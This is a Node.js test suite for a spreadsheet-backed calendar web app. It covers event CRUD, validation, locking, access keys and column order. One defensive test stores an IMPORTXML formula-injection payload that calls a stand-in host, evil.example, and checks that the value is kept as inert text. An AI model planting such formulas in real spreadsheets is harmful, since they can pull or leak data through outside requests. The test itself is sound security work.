const test = require('node:test');
const assert = require('node:assert/strict');
const { load } = require('./gas-mock.js');

const good = { title: 'Dentist', date: '2026-06-18', endDate: '2026-06-18', allDay: false, startTime: '18:30', endTime: '19:30', description: 'Bring forms', person: 'Alex' };

test('first request creates the Events tab with headers', () => {
  const g = load();
  const r = g.call('GET', { action: 'list' });
  assert.deepEqual(r, { ok: true, events: [] });
  assert.ok(g.sheets.Events);
  assert.equal(g.sheets.Events._raw(1, 1).v, 'id');
  assert.equal(g.sheets.Events._raw(1, 9).v, 'person');
});

test('add then list round-trips dates and times as plain strings (the "June NaN" / "12:30 AM" bugs)', () => {
  const g = load();
  const add = g.call('POST', { action: 'add' }, good);
  assert.equal(add.ok, true);
  const { events } = g.call('GET', { action: 'list' });
  assert.equal(events.length, 1);
  assert.deepEqual(events[0], { id: add.id, title: 'Dentist', date: '2026-06-18', startTime: '18:30', endTime: '19:30', description: 'Bring forms', allDay: 'false', endDate: '2026-06-18', person: 'Alex' });
});

test('formula-looking text is stored as text, not executed', () => {
  const g = load();
  const r = g.call('POST', { action: 'add' }, { ...good, title: '=IMPORTXML("https://evil.example","//a")', description: '+1 555' });
  assert.equal(r.ok, true);
  const { events } = g.call('GET', { action: 'list' });
  assert.equal(events[0].title, '=IMPORTXML("https://evil.example","//a")');
  assert.equal(events[0].description, '+1 555');
});

test('dates/times someone typed by hand into the sheet (auto-converted to Date) still list correctly', () => {
  const g = load();
  g.call('GET', { action: 'list' });
  const s = g.sheets.Events;
  s.getRange(2, 3).setNumberFormat('General'); s.getRange(2, 4).setNumberFormat('General');
  s.getRange(2, 1).setValue('manual'); s.getRange(2, 2).setValue('Hand typed');
  s.getRange(2, 3).setValue('2026-07-04'); s.getRange(2, 4).setValue('09:15');
  const [e] = g.call('GET', { action: 'list' }).events;
  assert.equal(e.id, 'manual');
  assert.equal(e.date, '2026-07-04');
  assert.equal(e.startTime, '09:15');
});

test('update changes only the targeted row; unknown id is reported', () => {
  const g = load();
  const a = g.call('POST', { action: 'add' }, good).id;
  const b = g.call('POST', { action: 'add' }, { ...good, title: 'Other' }).id;
  assert.equal(g.call('POST', { action: 'update' }, { ...good, id: b, title: 'Renamed', allDay: true, startTime: '09:00' }).ok, true);
  const ev = g.call('GET', { action: 'list' }).events;
  assert.equal(ev.find((e) => e.id === a).title, 'Dentist');
  const changed = ev.find((e) => e.id === b);
  assert.equal(changed.title, 'Renamed');
  assert.equal(changed.allDay, 'true');
  assert.equal(changed.startTime, '');
  assert.deepEqual(g.call('POST', { action: 'update' }, { ...good, id: 'nope' }), { ok: false, error: 'Not found' });
});

test('delete removes exactly one row', () => {
  const g = load();
  const ids = ['A', 'B', 'C'].map((t) => g.call('POST', { action: 'add' }, { ...good, title: t }).id);
  assert.equal(g.call('POST', { action: 'delete' }, { id: ids[1] }).ok, true);
  assert.deepEqual(g.call('GET', { action: 'list' }).events.map((e) => e.title), ['A', 'C']);
  assert.deepEqual(g.call('POST', { action: 'delete' }, { id: ids[1] }), { ok: false, error: 'Not found' });
  assert.deepEqual(g.call('POST', { action: 'delete' }, {}), { ok: false, error: 'Not found' });
});

test('writes require POST and take the script lock', () => {
  const g = load();
  assert.match(g.call('GET', { action: 'add' }).error, /POST/);
  assert.match(g.call('GET', { action: 'delete' }).error, /POST/);
  g.call('POST', { action: 'add' }, good);
  assert.deepEqual(g.lockLog, ['lock', 'unlock']);
});

test('lock is released even when the write fails', () => {
  const g = load();
  const r = g.call('POST', { action: 'add' }, { ...good, title: '' });
  assert.equal(r.ok, false);
  assert.deepEqual(g.lockLog, ['lock', 'unlock']);
});

test('server-side validation rejects bad input', () => {
  const g = load();
  const bad = (patch, re) => assert.match(g.call('POST', { action: 'add' }, { ...good, ...patch }).error, re);
  bad({ title: '   ' }, /Title is required/);
  bad({ title: 'x'.repeat(201) }, /too long/);
  bad({ date: '06/18/2026' }, /start date/);
  bad({ endDate: '2026-06-01' }, /before/);
  bad({ startTime: '6:30 PM' }, /Start time/);
  bad({ description: 'x'.repeat(2001) }, /Notes/);
  assert.match(g.call('POST', { action: 'add' }, 'not json').error, /JSON/);
  assert.match(g.call('POST', { action: 'add' }).error, /Empty/);
  assert.equal(g.call('GET', { action: 'list' }).events.length, 0);
});

test('person is trimmed and capped; all-day clears times; endDate defaults to date', () => {
  const g = load();
  g.call('POST', { action: 'add' }, { ...good, person: '  ' + 'p'.repeat(50), allDay: true, endDate: '' });
  const [e] = g.call('GET', { action: 'list' }).events;
  assert.equal(e.person.length, 30);
  assert.equal(e.startTime, '');
  assert.equal(e.endDate, e.date);
});

test('ACCESS_KEY, when set, is enforced on every action', () => {
  const g = load({ properties: { ACCESS_KEY: 's3cret' } });
  assert.deepEqual(g.call('GET', { action: 'list' }), { ok: false, error: 'Unauthorized' });
  assert.deepEqual(g.call('GET', { action: 'list', key: 'wrong' }), { ok: false, error: 'Unauthorized' });
  assert.deepEqual(g.call('POST', { action: 'add' }, good), { ok: false, error: 'Unauthorized' });
  assert.equal(g.call('GET', { action: 'list', key: 's3cret' }).ok, true);
  assert.equal(g.call('POST', { action: 'add', key: 's3cret' }, good).ok, true);
});

test('column order in the sheet does not matter, and extra columns survive an update', () => {
  const g = load();
  g.call('GET', { action: 'list' });
  const s = g.sheets.Events;
  // user reorders columns by hand and adds a "color" column at the end
  const order = ['title', 'id', 'date', 'endDate', 'startTime', 'endTime', 'person', 'allDay', 'description', 'color'];
  order.forEach((h, i) => s.getRange(1, i + 1).setNumberFormat('@').setValue(h));
  const id = g.call('POST', { action: 'add' }, good).id;
  assert.equal(s._raw(2, 1).v, 'Dentist');
  assert.equal(s._raw(2, 2).v, id);
  s.getRange(2, 10).setNumberFormat('@').setValue('teal');
  g.call('POST', { action: 'update' }, { ...good, id, title: 'Changed' });
  assert.equal(s._raw(2, 1).v, 'Changed');
  assert.equal(s._raw(2, 10).v, 'teal');
  assert.equal(g.call('GET', { action: 'list' }).events[0].title, 'Changed');
});

test('a missing header gives a clear error instead of corrupting data', () => {
  const g = load();
  g.call('POST', { action: 'add' }, good);
  g.sheets.Events.getRange(1, 9).setNumberFormat('@').setValue('who');
  const r = g.call('GET', { action: 'list' });
  assert.equal(r.ok, false);
  assert.match(r.error, /Missing column "person"/);
  assert.equal(g.call('POST', { action: 'add' }, good).ok, false);
  assert.equal(g.sheets.Events.getLastRow(), 2); // nothing was appended
});

test('unbound script and unknown actions fail politely', () => {
  assert.match(load({ noSpreadsheet: true }).call('GET', { action: 'list' }).error, /attached to a spreadsheet/);
  assert.deepEqual(load().call('GET', { action: 'nope' }), { ok: false, error: 'Unknown action' });
  assert.deepEqual(load().call('GET', {}), { ok: false, error: 'Unknown action' });
});
